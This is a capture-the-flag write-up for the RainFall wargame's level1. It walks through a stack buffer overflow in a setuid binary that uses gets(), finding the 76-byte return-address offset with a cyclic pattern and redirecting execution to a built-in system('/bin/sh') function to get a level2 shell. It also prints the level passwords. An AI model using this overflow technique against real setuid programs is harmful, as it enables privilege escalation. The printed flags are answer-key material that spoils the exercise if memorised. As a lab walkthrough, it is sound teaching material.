# level1

| | |
| --- | --- |
| login | `level1` / `1fe8a524fa4bec01ca4ea2a869af2a02260d4a7d5fe7e7c24d8617e6dca12d3a` (level0's flag) |
| next pass (level2) | `53a4a712787f40ec66c3c26c1f4b164dcad5552b038bb0addd69bf5bf6fa8e77` |

Another setuid binary, this one owned by level2. Run it and it just reads a line and exits
without a word:

```bash
level1@RainFall:~$ echo hi | ./level1
level1@RainFall:~$
```

Silently eating a whole line means it read it into a buffer. The only questions that matter:
how big is the buffer, and does it check. (It doesn't.)

`main` is three lines, and `gets()` is the bug (see `source`):

```
8048489:  lea  eax,[esp+0x10]      ; buf
8048490:  call gets                ; no length, anywhere
```

And there's a function `main` never calls:

```
08048444 <run>:
 8048472:  mov  DWORD PTR [esp],0x8048584   ; "/bin/sh"
 8048479:  call system
```

`run()` is a ready-made `system("/bin/sh")`. It's compiled in, it has an address, and the
program never reaches it on its own. So I reach it for it.

`gets` writes into `buf`, and the saved return address is **76 bytes** past the start. Where's
76 from? `main` parks `buf` at `esp+0x10` in a `0x50`-byte frame, but the `and esp,0xfffffff0`
alignment makes the exact buf-to-saved-EIP distance annoying to compute by hand, so measure it.
Feed a cyclic pattern (wiremask / `pattern_create`, every 4-byte window unique) and read back
what lands in EIP:

```bash
level1@RainFall:~$ gdb -q --batch -ex 'run < /tmp/pat' -ex 'info registers eip' ./level1
Program received signal SIGSEGV, Segmentation fault.
eip            0x63413563   0x63413563
```

EIP is `0x63413563`, which is `"c5Ac"` little-endian. Feed that to the generator's offset
lookup and it says **76**. So: 76 bytes of filler to reach the return address, then overwrite it
with `run`'s address (`0x08048444`, little-endian `\x44\x84\x04\x08`). When `main` hits its
`ret`, it returns into `run()`:

```bash
level1@RainFall:~$ (python /tmp/l1_exploit.py; cat) | ./level1
id
uid=2021(level2) ...
cat /home/user/level2/.pass
```

Two things that look like nothing and will cost you hours:

- The payload MUST end in `\n`. `gets()` reads until a newline, and without one it just sits
  there waiting, chewing your follow-up commands as if they were still the password. If you
  ever lose six hours to a shell that "does nothing", check for the missing `\n`. Not that that
  happened to anyone.
- The trailing `cat` keeps stdin open so the spawned shell doesn't die the instant it's born.
